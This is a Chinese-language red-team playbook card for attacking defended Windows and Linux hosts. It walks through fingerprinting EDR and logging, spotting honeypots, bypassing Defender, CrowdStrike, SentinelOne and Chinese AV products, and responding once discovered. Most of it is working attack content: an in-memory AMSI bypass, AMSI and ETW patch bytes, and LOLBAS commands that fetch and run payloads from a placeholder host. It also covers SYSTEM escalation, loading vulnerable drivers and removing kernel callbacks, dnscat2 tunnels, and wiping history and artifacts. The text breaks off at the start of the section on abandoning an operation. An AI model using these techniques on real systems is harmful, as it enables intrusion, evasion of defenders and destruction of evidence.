# COUNTER-OPS — 反制与对抗作战卡
> **本卡定位**：目标侧有防御时怎么打、被打断之后怎么收。前接 `c2-covert`（把通道架起来）、`anti-forensics`（打完怎么清），本卡补中间那层判断：先读防御栈，再按 EDR × 权限 × 网络选手法，最后按分钟定处置节奏。
> **本卡定位**：每条判据给可粘贴命令 + "看哪个字段"，每条手法标它对哪种 EDR 有效、会落在哪条遥测里（Sysmon EID / ETW 会话 / minifilter / 内核回调 / WEF 转发）。
> **本卡定位**：全卡七段，条目编号与目录一一对应：识别防御栈(1-4) → 蜜罐诱饵(5-8) → 绕过矩阵(9-12) → 被发现处置(13-16) → 对抗 SOC 节奏(17-20) → 演练与实网分界(21-22) → 失败复盘(23-24)。

```
卡 ID      : COUNTER-OPS
域         : post-exp-ops / counter-ops
覆盖条目   : 24（识别 4 / 诱饵 4 / 绕过 4 / 处置 4 / 节奏 4 / 分界 2 / 复盘 2）
依赖工具   : whoami · fltmc · sc · reg · wevtutil · auditpol · logman · Get-MpPreference
             nmap · curl · openssl · ssh-keyscan · tcpdump · SysWhispers3 · sc.exe(create)
判据口径   : 每条命令后跟【看什么】——只看指定字段，不读满屏输出
判定单位   : 主机（不是网段）。一台主机的防御栈 = 进程组 + 服务组 + minifilter + 日志管道
```

## 目录

| 段 | 内容 | 条目 |
|---|---|---|
| 一 | 识别目标的防御栈 | 1–4 |
| 二 | 蜜罐与诱饵识别 | 5–8 |
| 三 | 绕过选择矩阵 | 9–12 |
| 四 | 被发现后的处置 | 13–16 |
| 五 | 对抗 SOC 的节奏 | 17–20 |
| 六 | 演练与实网的分界 | 21–22 |
| 七 | 失败复盘清单 | 23–24 |

---

## 一、识别目标的防御栈
### 1. EDR/AV 指纹：进程、服务、驱动、minifilter 四层取证
按"进程 → 服务 → 驱动 → minifilter → ELAM"顺序取一遍，干净主机 8 分钟全量。核心判据是**签名主体**，不是进程名——改名保签名是安全产品的基础操作。
```powershell
# ① 安全产品自报（SecurityCenter2 只登记传统 AV，EDR 多数不在此列）
Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct |
  Select-Object displayName,productState,pathToSignedProductExe | Format-Table -Auto

# ② 进程层：按签名主体抓，签名主体空白的单独立项（那是蓝队自写工具）
Get-Process | ForEach-Object {
  $p = $_.Path
  if ($p) { $s = (Get-AuthenticodeSignature $p).SignerCertificate.Subject
    [pscustomobject]@{ Name=$_.Name; Signer=$s; Path=$p } }
} | Where-Object { $_.Signer -match 'CrowdStrike|SentinelOne|Microsoft Windows|Huorong|Qihoo|360|QAX|Sangfor|Tencent|Kingsoft|Kaspersky|ESET|Symantec|Trend Micro|Palo Alto|Carbon Black|Bitdefender|Avast|McAfee|Cylance|Elastic' } |
  Sort-Object Signer | Format-Table -Auto
```
【看什么】`Signer` 列。

进程名速查表（现场以②的签名结果为准，下表用于快速归类）：

| 产品 | 进程 | 驱动 / 服务 | 备注 |
|---|---|---|---|
| CrowdStrike Falcon | `CSFalconService.exe`、`CSFalconContainer.exe` | `CSFalconService`、`csagent`、`CSDeviceControl`、`CSFirmwareAnalysis` | 内核回调 + 用户态 hook 双份；`CSFalconContainer` 说明上了容器 |
| SentinelOne | `SentinelAgent.exe`、`SentinelAgentWorker.exe`、`SentinelStaticEngine.exe`、`SentinelHelperService.exe` | `SentinelAgent`、`SentinelMonitor`、`SentinelStaticEngine` | StaticEngine 常驻 = 静态扫描在线，落盘文件必被扫 |
| Defender | `MsMpEng.exe`、`MpDefenderCoreService.exe`、`NisSrv.exe`、`MpCmdRun.exe` | `WinDefend`、`WdFilter`、`WdBoot`、`WdNisDrv` | `WdFilter` 是 minifilter，`WdBoot` 是 ELAM |
| 火绒 | `HipsDaemon.exe`、`HipsTray.exe`、`HipsMain.exe`、`usysdiag.exe` | `sysdiag`、`hrwfpdrv` | 规则偏特征 + 自保护；`hrwfpdrv` 是网络过滤 |
| 360 终端/卫士 | `ZhuDongFangYu.exe`、`360Tray.exe`、`360Safe.exe`、`360sd.exe` | `360Box`、`360AntiHacker`、`360AvFlt`、`360FsFlt` | 主动防御进程在 = 行为拦截在；`360Box` 是沙箱/重定向 |
| 腾讯管家 / 金山毒霸 | `QQPCTray.exe`、`QQPCRTP.exe`、`kxetray.exe` | `TAOAccelerator`、`QPCore`、`KWatch3`、`kisknl` | 云查为主 |
| Cortex XDR / Carbon Black | `cyserver.exe`、`cytool.exe`、`RepMgr.exe`、`cb.exe` | `cyserver`、`CyProtectDrv`、`CarbonBlack`、`CbKernel` | `cytool` 在本机 = 管理端在线 |
| Kaspersky / ESET | `avp.exe`、`ekrn.exe` | `klif`、`klflt`、`eamonm`、`ehdrv` | `klif` 是文件过滤 |
| Symantec / Trend | `ccSvcHst.exe`、`Ntrtscan.exe`、`TmCCSF.exe` | `SymEFA`、`SRTSP`、`TmXDR` | |

【看什么】表中有进程、服务已停 = 装了没跑（可以正面打）；进程与服务同时在 = 全功能运行。
```powershell
# ③ 服务层：安全产品的服务名、启动类型、真实路径
Get-CimInstance Win32_Service | Where-Object { $_.PathName -match 'Falcon|Sentinel|MsMpEng|Hips|360|QAX|Sangfor|QQPC|kxetray|avp|ekrn|ccSvcHst|cy' } |
  Select-Object Name,DisplayName,State,StartMode,PathName | Format-Table -Auto

# ④ 驱动层：只留第三方、正在跑的（系统自带过滤掉）
Get-CimInstance Win32_SystemDriver | Where-Object { $_.State -eq 'Running' -and $_.PathName -notmatch '\\(ACPI|ntfs|volsnap|storport|disk|partmgr|volmgr|Wdf|mup|npfs|msfs)\b' } |
  Select-Object Name,DisplayName,PathName | Sort-Object Name

# ⑤ minifilter + 第三方驱动签名：文件过滤全挂在这，Altitude 320000-329999 是杀软段
fltmc filters; fltmc instances -v WdFilter
Get-ChildItem C:\Windows\System32\drivers\*.sys | ForEach-Object {
  $s=(Get-AuthenticodeSignature $_.FullName).SignerCertificate.Subject
  if ($s -and $s -notmatch 'Microsoft') { "$($_.Name)`t$s" } } | Sort-Object

# ⑥ ELAM：启动早期加载的驱动（EDR 的早期加载标记）
Get-WinEvent -FilterHashtable @{LogName='System';ProviderName='Microsoft-Windows-CodeIntegrity';Id=3033,3077} -MaxEvents 40 |
  Select-Object TimeCreated,Id,@{n='Msg';e={$_.Message.Substring(0,[Math]::Min(160,$_.Message.Length))}} | Format-Table -Wrap

# ⑦ 内核防护：VBS/HVCI/Credential Guard 开着，内核级手法先废一半
Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard |
  Select-Object VirtualizationBasedSecurityStatus,SecurityServicesConfigured,SecurityServicesRunning
bcdedit /enum "{current}" | findstr /i "hypervisorlaunchtype testsigning nointegritychecks"
```
【看什么】`fltmc filters` 的 `Altitude` 列：320000–329999 = FSFilter Anti-Virus 段（文件监控、勒索回滚、驱动拦截都在这一段），360000+ = 活动监视。`SecurityServicesRunning` 含 1（Credential Guard）或 2（HVCI）→ lsass 直读、未签名驱动、内核补丁同时失效；`testsigning Yes` → 目标自己开了测试签名，BYOVD 门槛贴地。

### 2. 从行为反推：哪些命令被拦、哪些特权被摘
不读产品文档，直接量本机的实际拦截面。同一批命令跑一遍看延迟分布，异常一致的额外延迟或直接失败 = 命中规则。
```powershell
$cmds = @('whoami /priv','whoami /groups','net group "domain admins" /domain','nltest /dclist:',
 'nltest /domain_trusts','vssadmin list shadows','ntdsutil "ac i ntds" q q',
 'reg save hklm\sam C:\Windows\Temp\a.hiv','mshta about:blank')
foreach($c in $cmds){
  $sw=[Diagnostics.Stopwatch]::StartNew(); cmd /c "$c 2>&1" | Out-Null; $sw.Stop()
  "{0,-46} {1,7} ms" -f $c,$sw.ElapsedMilliseconds }
```
【看什么】两两对比。`whoami /priv` 20ms 而 `nltest /dclist:` 2.8s 且输出被截断 → 域侦察被挂钩子；管理员执行 `reg save hklm\sam` 返回 `Access is denied`（`0x80070005`）→ 句柄访问在用户态被拦。
```powershell
whoami /priv                                     # 管理员缺 SeDebugPrivilege = 有令牌收缩策略
whoami /groups | findstr /i "Mandatory Label"     # 完整性级别
reg query "HKLM\SOFTWARE\Microsoft\AMSI\Providers" /s
logman query -ets                                 # 有 Threat-Intelligence 会话 = syscall 级遥测有订阅方
logman query providers | findstr /i "Threat-Intelligence AMSI Defender WinTrust"
```
【看什么】`SeDebugPrivilege`、`SeImpersonatePrivilege`、`SeLoadDriverPrivilege` 三项：缺 `SeLoadDriverPrivilege` → 驱动路线先断；缺 `SeImpersonatePrivilege` → 土豆家族全线失效。

### 3. 网络侧：DNS 是否被代理、出网开在哪、有没有 TLS 中间人
```bash
for p in 53 80 443 8080 8443 22 25 465 587 123; do
  timeout 3 bash -c "echo > /dev/tcp/[外网IP]/$p" 2>/dev/null && echo "$p open" || echo "$p blocked"; done
nslookup example.com; nslookup example.com 8.8.8.8          # 两次结果不同 = DNS 代理或分流器
curl.exe -s -m 5 -H "accept: application/dns-json" "https://1.1.1.1/dns-query?name=example.com&type=A"
curl.exe -sv --max-time 6 https://example.com 2>&1 | grep -E 'subject:|issuer:|SSL certificate'
openssl s_client -connect example.com:443 -servername example.com -showcerts </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates
```
【看什么】`issuer=`。公网站点出现 `issuer=C = CN, O = [企业名], CN = [企业名] SSL Inspection CA` 一类自签企业根 → 全流量被解，HTTP 层伪装（域前置、SNI 白名单）按"明文会被看到"重新设计。`nslookup 8.8.8.8` 超时但 DoH 返回 JSON → UDP/53 被堵、443 放行。
```powershell
netsh winhttp show proxy
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" /v AutoConfigURL
Get-ChildItem Cert:\LocalMachine\Root | Where-Object { $_.Subject -eq $_.Issuer -and $_.Subject -notmatch 'Microsoft|DigiCert|VeriSign|GlobalSign|Baltimore|Entrust|USERTrust|ISRG' } |
  Select-Object Subject,Thumbprint,NotBefore | Format-Table -Auto
```
【看什么】`AutoConfigURL` 有值 = 有 PAC，PAC 里就是全公司出网白名单；`curl [PAC_URL]` 直接下，等于拿到放行域名表。

### 4. 日志与 SIEM 的痕迹：本机记什么、往哪送
本机记什么决定动作粒度，往哪送决定清场有没有意义。
```powershell
Get-WinEvent -ListLog Microsoft-Windows-Sysmon/Operational -ErrorAction SilentlyContinue | Select-Object LogName,IsEnabled,RecordCount
Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational -MaxEvents 3 | Select-Object TimeCreated,Id,@{n='M';e={$_.Message.Substring(0,120)}}
sc.exe qc sysmon64
auditpol /get /category:* | findstr /i "进程创建 登录/注销 账户登录 对象访问 策略更改 详细跟踪"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription"
wecutil es                                       # 有订阅 = 日志出本机，本地删了 SIEM 还有
```
【看什么】`ProcessCreationIncludeCmdLine_Enabled=1` 且 Sysmon EID 1 有记录 → 每条命令行进 SIEM，后续命令按"全文会被审阅"设计语义（参数里不出现 `mimikatz`、`-enc`、`sekurlsa` 这类串）。
```bash
systemctl is-active auditd rsyslog systemd-journald 2>/dev/null
auditctl -s; auditctl -l | head -40
grep -h -- '-k ' /etc/audit/rules.d/*.rules 2>/dev/null | head -30
ps -eo pid,comm,args --no-headers | grep -Ei 'auditd|osquery|falcon|sentinel|wazuh|auditbeat|filebeat|sysdig|velociraptor|tanium|splunk' | grep -v grep
ss -lntup 2>/dev/null | grep -E ':(514|1514|6514|6515|8088|8089)\b'
```
【看什么】`auditctl -l` 里出现 `-w /etc/passwd -p wa` 或 `-a always,exit -F arch=b64 -S execve` → 关键文件与全量 execve 都在记，落地文件与命令历史按全量被记来规划。`ss` 里 6514/1514 有目标 = rsyslog/WEF 转发在线。

---

## 二、蜜罐与诱饵识别
### 5. 蜜罐特征：太完美的服务、太一致的延迟、太干净的文件系统
```bash
nmap -Pn -sV --version-light -p- --min-rate 300 --max-retries 1 [IP] -oA hb_[IP]
# 延迟分布：蜜罐的响应由固定脚本产生，抖动极小
for i in $(seq 1 20); do curl -o /dev/null -s -w '%{time_total}\n' http://[IP]/ ; done \
  | awk '{s+=$1; q+=$1*$1} END {m=s/NR; printf "mean=%.4f sd=%.4f\n", m, sqrt(q/NR-m*m)}'
nmap -Pn -O --osscan-guess [IP]; python3 ja3.py -s [IP]:443
```
【看什么】三个数：① 开放端口数与高危服务数——一台主机同开 21/23/445/3306/6379/9200 且全部"可利用"，是蜜罐堆料；② `sd` 值——真实业务主机 curl 抖动 sd 在 0.02 以上，蜜罐低于 0.005；③ `nmap -O` 的 OS 与 `Server:` 头声称的系统不一致。
```powershell
Get-CimInstance Win32_OperatingSystem | Select-Object LastBootUpTime,InstallDate
(Get-ChildItem C:\Windows\System32 -File | Sort-Object LastWriteTime | Select-Object -First 1).LastWriteTime
whoami /user                                     # SID 后缀在多台"不同客户"主机上相同 = 同镜像克隆
Get-CimInstance Win32_ComputerSystemProduct | Select-Object UUID,Vendor,Version
```
【看什么】`LastBootUpTime` 三天前、`InstallDate` 是 2019 年、全盘文件 `LastWriteTime` 集中在同一天 → 快照复制的靶机/蜜罐。
```bash
# 多主机同一 SSH host key = 同一镜像（蜜罐农场最强判据之一）
for ip in [IP1] [IP2] [IP3]; do echo -n "$ip "; ssh-keyscan -T 3 -t rsa $ip 2>/dev/null | awk '{print $3}' | sha256sum; done
```
【看什么】三行 sha256 完全相同 → 三台"不同主机"是同一镜像。真实环境三台服务器 host key 各不相同。

### 6. 蜜标（canary token）：文档 / 凭据 / 主机诱饵的识别
蜜标不挡你，只上报。触发即暴露，识别目标是**碰之前先看形状**。

诱饵高频命名与位置：桌面与文档目录的 `passwords.xlsx`、`VPN账号密码.txt`、`IT_Backup_Credentials.docx`、`网络拓扑图.vsdx`、`服务器清单.xlsx`、`id_rsa`、`.aws/credentials`、`config.bak`；共享盘根的 `财务_2024.zip`、`员工信息.xls`；浏览器书签里的 `内网入口`。
```bash
strings -n 8 [文件] | grep -Eo 'https?://[^ "]+' | sort -u
unzip -p [文件] word/_rels/document.xml.rels | grep -o 'Target="http[^"]*"'   # docx/xlsx 的外部关系
strings -n 6 [文件] | grep -Ei 'canarytokens|canary\.tools|thinkst|dnslog|ceye\.io|burpcollaborator|interact\.sh'
```
【看什么】URL 里的随机长串（`http://[32位随机].canarytokens.com/...`）、1×1 GIF 引用、指向 `*.canary.tools` 的 DNS 名。命中即"这份文件是被放这儿的"。
```powershell
Get-ChildItem $env:USERPROFILE\Desktop,$env:USERPROFILE\Documents,$env:USERPROFILE\Downloads -Recurse -Force -Include *.lnk,*.url,*.rdp,*.kdbx,*.pem,*.ppk -ErrorAction SilentlyContinue | Select-Object FullName,Length,CreationTime
$sh = New-Object -ComObject WScript.Shell
Get-ChildItem $env:USERPROFILE\Desktop\*.lnk | ForEach-Object { $l=$sh.CreateShortcut($_.FullName); "$($_.Name) -> $($l.TargetPath) $($l.Arguments)" }
cmdkey /list
```
【看什么】`CreationTime` 与周围文件差几小时、`Length` 是 1KB 级的"密码表"、`.lnk` 的 `Arguments` 带外链。`cmdkey /list` 里出现名字漂亮却从未登录过的条目（`svc_backup_domain`）= 投喂型凭据，登录就是通报。

### 7. 判断方法：低危探测看有没有"人为"响应
拿一个不存在的对象去碰，看对方怎么答。真实系统对不存在的东西给标准错，蜜罐/演练系统给"设计过的"错。
```bash
R=$(head -c 16 /dev/urandom | base64 | tr -dc 'a-z0-9' | head -c 16)
for p in "/$R" "/$R.php" "/api/v1/$R" "/.git/$R"; do printf '%-28s ' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' "http://[IP]$p"; done
echo test > /tmp/[随机名].txt; ls -l /tmp/[随机名].txt      # 写入-回读：只读快照会回滚
```
【看什么】四种响应里任一种给 `200` + 固定 body，或 `404` 但 body 长度完全一致且带"欢迎/请登录"文案 → 人工搭的。写入的文件 30 秒后消失或属性回滚 → 快照型沙箱。
```powershell
Get-ChildItem C:\inetpub,C:\Users\<USER> -Recurse -File -ErrorAction SilentlyContinue |
  Group-Object {$_.CreationTime.ToString('yyyy-MM-dd HH:mm:ss')} | Sort-Object Count -Descending | Select-Object -First 5 Count,Name
Get-Process | Where-Object { $_.ProcessName -match 'wireshark|dumpcap|tcpdump|procmon|procexp|fiddler|mitmproxy|inetsim|cuckoo|volatility|api-monitor|regshot' } | Select-Object ProcessName,Id,Path
```
【看什么】分组里几十个文件同秒创建 = 批量铺的诱饵目录。第二条有任何命中 = 这台机器上有眼睛，动作按"正在被观察"处理，改节奏不改手法。

### 8. 高危场景：靶场/演练环境与实网环境的节奏区分
两者差别不在打不打，在**打错一次的代价**：靶场打错只丢分，实网打错触发 IR 并冻结整条链。

| 维度 | 靶场/演练 | 实网 |
|---|---|---|
| 节奏 | 可以高速，15 分钟拿一台 | 低速，一台 30–120 分钟 |
| 噪音 | 允许告警，演练就是比谁先拿分 | 单主机每小时 ≤1 条中危 |
| 破坏性动作 | 可重启服务、可改配置 | 只读优先，写操作先算回滚 |
| 凭据使用 | 拿到就用 | 先看归属与登录时间，避开活跃账号 |
| 持久化 | 越多越好，防被清 | 两条足矣，越少越好 |
| 数据 | 可整库导出 | 抽样 2–3 条证明可达即可 |
| 清场 | 可留 | 必须恢复原状，时间戳对齐 |

【看什么】开工前 30 秒定环境性质的四个判据：① 域名后缀（`.test`/`.local`/`.lab` vs 真实备案域名）；② 主机名规律（`web01-win` 连号 vs 业务命名）；③ IP 段是否整段连续且全存活；④ 是否存在与业务无关的"完美"服务。四条命中三条 → 按靶场节奏，保留实网纪律。

---

## 三、绕过选择矩阵
### 9. 按 EDR 类型选手法
**Defender** —— 战场在 AMSI 与 ETW 两条链上，另一个弱点是配置面。
```powershell
Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,BehaviorMonitorEnabled,AntivirusSignatureVersion,IsTamperProtected
Get-MpPreference | Select-Object DisableRealtimeMonitoring,ExclusionPath,ExclusionProcess,EnableControlledFolderAccess
(Get-MpPreference).AttackSurfaceReductionRules_Ids; (Get-MpPreference).AttackSurfaceReductionRules_Actions
reg query "HKLM\SOFTWARE\Microsoft\Windows Defender\Features" /v TamperProtection
```
【看什么】`IsTamperProtected=1` → 改配置无效，走内存侧；`AttackSurfaceReductionRules_Actions` 全 1（Block）→ `rundll32`、`mshta`、`wmic`、脚本执行类 LOLBAS 全废；`ExclusionPath` 非空 → 目标自己留的排除目录，是最省事的落点。

手法：① AMSI——`amsi.dll` 的 `AmsiScanBuffer` 首字节改 `B8 57 00 07 80 C3`（`mov eax,0x80070057; ret`），或改 `AmsiUtils` 的 `amsiInitFailed`；② ETW——`ntdll!EtwEventWrite` 首字节写 `C3`；③ 直接系统调用——`python3 syswhispers.py --preset common -m jumper_randomized -o syscalls` 编出 `SysWhispers.c/h/.asm` 后替换 `Nt*` 调用，绕用户态 hook（内核回调照记进程/线程/镜像）。
```powershell
# AMSI 现改（PowerShell 内联）
$a=[Ref].Assembly.GetTypes(); foreach($b in $a){ if($b.Name -like "*iUtils"){$c=$b} }
$d=$c.GetFields('NonPublic,Static'); foreach($e in $d){ if($e.Name -like "*Context"){$f=$e} }
$g=$f.GetValue($null); [IntPtr]$ptr=$g; [Int32[]]$buf=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)
```

**CrowdStrike** —— 用户态 hook 与内核回调双份，静态落地物必被云查。有效面：不落盘（内存加载、`NtCreateSection` 映射）、签名 LOLBIN 做宿主、走原生管理协议（WinRM/SMB/RDP 的会话，Falcon 对协议本身记录粒度粗）。约束：内核回调看"谁加载了什么"，避免 `CreateRemoteThread` 进受保进程；横向优先 `winrs`/`Invoke-Command`，其次 `smbexec`，`psexec` 排最后（服务创建 + `PSEXESVC` 落地是高置信规则）。`CSDeviceControl` 在跑 → USB 管控开着，物理媒介带数据先断。

**SentinelOne** —— Storyline 把进程树、命令行、网络、文件串成完整叙事，静态引擎扫落地文件。有效面：拆叙事，一段完整攻击拆成多个独立动作，各用不同父进程、不同时段、不同账号。约束：`-enc`、`FromBase64String`、`IEX`、`DownloadString` 是静态规则核心；改手写 HTTP 客户端 + 本地解析，命令行里不出现编码与下载语义；不落盘就没有静态扫描这一步。

**国产（火绒 / 360 / 奇安信 / 深信服）** —— 规则偏特征与本地行为，云查比例低。有效面：重编译自写工具（改编译器版本、去符号、改资源段、字符串拼接），避开已被收录的公开工具 hash。约束：360 的 `360Box` 与自保护驱动对进程、服务、注册表做双份镜像，正面停服务会立刻通报；火绒覆盖 `certutil -urlcache`、`bitsadmin /transfer` 一类下载串。打法：走管理通道（WMI/WinRM/RDP），让动作发生在"运维该在的地方"。

### 10. 按权限选手法

| 权限 | 可用原语 | 代表命令 |
|---|---|---|
| 普通用户 | LOLBAS（签名系统二进制执行任意动作） | 见下 |
| 管理员 | 服务、计划任务、WMI、Run 键、`SeLoadDriverPrivilege` | `sc.exe create`、`schtasks /ru SYSTEM`、`wmic process call create` |
| SYSTEM | 驱动加载、任意进程读写、令牌 | `sc.exe create type= kernel`、BYOVD |
| 内核 | 摘回调、摘 ETW-TI、摘 minifilter | 见下方四步 |

```cmd
:: LOLBAS 六条（普通用户，全部签名二进制）
certutil -urlcache -split -f http://[host]/[f].bin C:\Users\<USER>\a.dat
bitsadmin /transfer j /download /priority normal http://[host]/[f].bin C:\Users\<USER>\a.dat
mshta http://[host]/[f].hta
regsvr32 /s /n /u /i:http://[host]/[f].sct scrobj.dll
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://[host]/[f].sct")
wmic process call create "cmd /c [cmd]"
:: 管理员 → SYSTEM
sc.exe create [svc] binPath= "C:\Windows\System32\cmd.exe /c [cmd]" type= own start= demand && sc.exe start [svc] && sc.exe delete [svc]
schtasks /create /tn [t] /tr "cmd /c [cmd]" /sc once /st 00:00 /ru SYSTEM /rl highest && schtasks /run /tn [t]
PrintSpoofer.exe -i -c cmd
:: SYSTEM → 内核（驱动先落 C:\Windows\Temp\，用完卸载并删文件）
sc.exe create [drv] type= kernel binPath= C:\Windows\Temp\[drv].sys start= demand && sc.exe start [drv]
sc.exe stop [drv] && sc.exe delete [drv] && del /f /q C:\Windows\Temp\[drv].sys
```

已知可用带漏洞驱动（按公开利用成熟度排）：

| 驱动 | 出处 | 能力 | 编号 |
|---|---|---|---|
| `RTCore64.sys` | MSI Afterburner | 任意物理/虚拟内存读写、MSR | CVE-2019-16098 |
| `gdrv.sys` | Gigabyte 主板工具 | 任意物理内存读写 | CVE-2018-19320 |
| `iqvw64e.sys` | Intel 网卡诊断 | 任意内核内存读写 | CVE-2015-2291 |
| `dbutil_2_3.sys` | Dell Firmware Update | 任意内核读写 | CVE-2021-21551 |
| `EneIo64.sys` | ENE 灯效控制 | 物理内存读写 | 2021 公开 PoC |
| `WinRing0x64.sys` | 多款硬件监控软件 | I/O 端口、MSR、物理内存 | 多份公开利用 |
| `mhyprot2.sys` | 游戏反外挂 | 杀进程、读内存 | 被多次滥用 |
| `viragt64.sys` | TG Soft Vir.IT | 杀进程 | 2021 被滥用 |
| `AsIO3.sys` | ASUS 主板工具 | I/O 与 MSR 访问 | 2022 公开 |

内核侧摘回调（拿到任意写之后的四步，偏移从 `ntkrnlmp.pdb` 取）：
```
① 进程/线程/镜像回调：nt!PspCreateProcessNotifyRoutine（64 项数组）→ 目标项清零
② ETW-TI：nt!EtwThreatIntProvRegHandle → IsEnabled/Level 清零，syscall 级遥测断开
③ minifilter：FltEnumerateFilters 遍历 → FLT_FILTER->GlobalData->Frame 摘链
④ 注册表回调：nt!CallbackList 遍历 → 对应 CmRegisterCallbackEx 项摘链
```
【看什么】每步做完立刻用原始 API 复测（`NtQuerySystemInformation` 拿进程列表、`FltEnumerateFilters` 看 filter 数）。回调没断说明写到了错误偏移，别继续往下做。

### 11. 按网络条件选通道

| 条件 | 判据命令 | 通道 | 带宽实测 |
|---|---|---|---|
| 能出网（443 直连） | `curl -s -m 5 https://[host]` | HTTPS / WSS / Sliver mTLS | 200–2000 KB/s |
| 只能 DNS | `nslookup -type=txt [随机].[域] [内网DNS]` 有应答 | dnscat2 / iodine | 3–15 KB/s |
| 只能 443 + SNI 检查 | `openssl s_client -connect [host]:443 -servername [白名单域]` | 域前置 / DoH / 伪装更新流量 | 100–800 KB/s |
| 只能 8080 代理 | `curl -x http://[proxy]:8080 https://[host]` | HTTP CONNECT 隧道 / chisel | 视代理 |
| 完全隔离 | `Test-NetConnection [外网] -Port 443` 全 False | DMZ 跳板 / 邮件 / 内网到有出口的段 | 内网千兆 |

```bash
dnscat2-server [域]; ./dnscat2 --dns server=[IP],port=53 [域]        # 隧道两端
dig +short TXT [随机].yourdomain.com @[权威NS]                        # 权威侧能看到 = 出站 53 可用
```
【看什么】`dig` 在权威侧出现查询 = 出站 UDP/53 到任意递归可用；只能到内网 DNS 时，`nslookup -type=txt [随机].[你的域] [内网DNS]` 返回 `NXDOMAIN` 之外的应答 = 该 DNS 转发外部域。

### 12. 决策表：EDR × 权限 × 网络 → 手法 + 暴露度
暴露度 1–5：1 = 不产生新遥测，2 = 只落常规进程事件，3 = 落命令行全文，4 = 落高危规则，5 = 直接弹告警。

| EDR | 权限 | 网络 | 手法 | 暴露度 |
|---|---|---|---|---|
| Defender（ASR 全开） | 普通用户 | 能出网 | 内存加载 .NET assembly + AMSI patch + ETW patch | 3 |
| Defender（ASR 全开） | 管理员 | 能出网 | 加入 `ExclusionPath` 后落盘执行 | 2（改配置本身 4） |
| Defender（无 ASR） | 普通用户 | 只能 443 | `certutil` 拉取 + `rundll32` 执行 | 3 |
| CrowdStrike | 普通用户 | 能出网 | 签名 LOLBIN 宿主 + 内存加载 + 直接系统调用 | 2 |
| CrowdStrike | 管理员 | 内网为主 | `winrs` 横向替代 `psexec` | 2 |
| CrowdStrike | SYSTEM | 完全隔离 | 命名管道 + 令牌的内存内横向，不落盘 | 3 |
| SentinelOne | 普通用户 | 只能 443 | 拆叙事：单动作单进程，走 DoH 通道 | 3 |
| SentinelOne | 管理员 | 能出网 | 服务创建拆两步（先写路径后改 binPath） | 3 |
| 火绒 | 普通用户 | 能出网 | 自编译小工具 + 无下载语义的分块读取 | 2 |
| 火绒 | SYSTEM | 任意 | BYOVD 摘回调（`RTCore64.sys`） | 4 |
| 360（自保护开） | 管理员 | 任意 | 走 WMI/WinRM 管理面，本地不碰服务与注册表 | 2 |
| 360（自保护开） | SYSTEM | 任意 | 不正面打自保护，只做数据面读取 | 3 |
| EDR + 全流量 | 管理员 | 只能 443 + SNI 白名单 | 域前置到白名单域 + 二进制分片走 WSS | 4 |
| 无 EDR（仅 Sysmon） | 任意 | 任意 | 常规工具链直接上，重点在命令行语义 | 3 |

---

## 四、被发现后的处置
### 13. 判断"是否已被发现"
七个信号，命中两个即按"已暴露"处理。
```powershell
Test-NetConnection -ComputerName [C2] -Port 443 -InformationLevel Quiet          # ① 出网由通变不通
Measure-Command { cmd /c "whoami /groups >nul" } | Select-Object TotalMilliseconds # ② 延迟偏离基线
Get-CimInstance Win32_Service | Where-Object { $_.Name -match 'PSEXESVC|remcom|winston|CrowdResponse|Velociraptor|Tanium' } | Select-Object Name,State,PathName
Get-Process | Where-Object { $_.ProcessName -match 'psexec|KAPE|Velociraptor|Autorunsc|CyLR|MpCmdRun|winpmem|FTK|EnCase|LiveResponse' } | Select-Object ProcessName,Id,Path  # ③ 蓝队上机
net use \\[host]\c$ /user:[域]\[账号]                                             # ④ 凭据失效
Get-NetFirewallRule -Enabled True | Where-Object { $_.DisplayName -match '[C2IP]|Block' } | Select-Object DisplayName,Direction,Action,CreationTime  # ⑤ 新封禁
```
```bash
tcpdump -nn -i eth0 'tcp[tcpflags] & tcp-syn != 0 and not port 22' -c 200   # ⑥ 目标开始扫你的 IP
ss -tan state syn-recv | wc -l
tail -f /root/c2/[session].log | grep -Ei 'reset|handshake|EOF|timeout'      # ⑦ 会话无故断开
```
【看什么】① 由通变不通而 `nslookup` 正常 = 端口级封禁；③ 出现 `PSEXESVC` 或 `Velociraptor` = 蓝队已上机、每个动作在被实时看；⑤ 的 `CreationTime` 集中在你上一个动作后 10 分钟内 = 规则按你的行为写的；⑥ 有 SYN 从目标段发来 = 反查启动。

### 14. 立即动作清单（按分钟）

| 时间 | 动作 | 命令 / 判据 |
|---|---|---|
| T+0 | 停手，不下新任务，跑着的命令让它跑完 | C2 侧 `sessions` 断开，只停不追 |
| T+2 | 清当前会话落地物（只清自己放的） | `del /f /q C:\ProgramData\[x].dat C:\Windows\Temp\[drv].sys` |
| T+3 | 清本地命令历史 | `Remove-Item (Get-PSReadlineOption).HistorySavePath -Force; Clear-History` |
| T+5 | 收掉暴露度最高的那条持久化，保留最隐蔽的一条 | `schtasks /delete /tn [t] /f`、`sc.exe delete [svc]`、`reg delete [键] /f` |
| T+8 | 换通道：新域名、新 IP、换 ASN、换协议 | 新 C2 profile，旧 beacon 全停 |
| T+10 | 换身份：停用已暴露凭据，改用未动过的账号 | 没有新凭据就转观察 |
| T+12 | 时间戳对齐一次 | 见 `anti-forensics` 卡时间戳一节 |
| T+30 | 转观察：24 小时零动作，只看蓝队反应 | 只读监控，不登录、不探测 |
| T+24h | 判定：恢复 / 换目标 / 弃守 | 见第 15 条 |

【看什么】T+0 到 T+2 之间最重要的一条：**不要在同一台主机上做"清理"以外的事**。被发现的瞬间，主机上每个新进程都会进 IR 的时间线，多做一个动作就多一条证据链节点。

### 15. 弃守判断
五条命中任意两条即弃守，不谈判、不追加投入。

| 条件 | 判据 | 为什么是终点 |
|---|---|---|
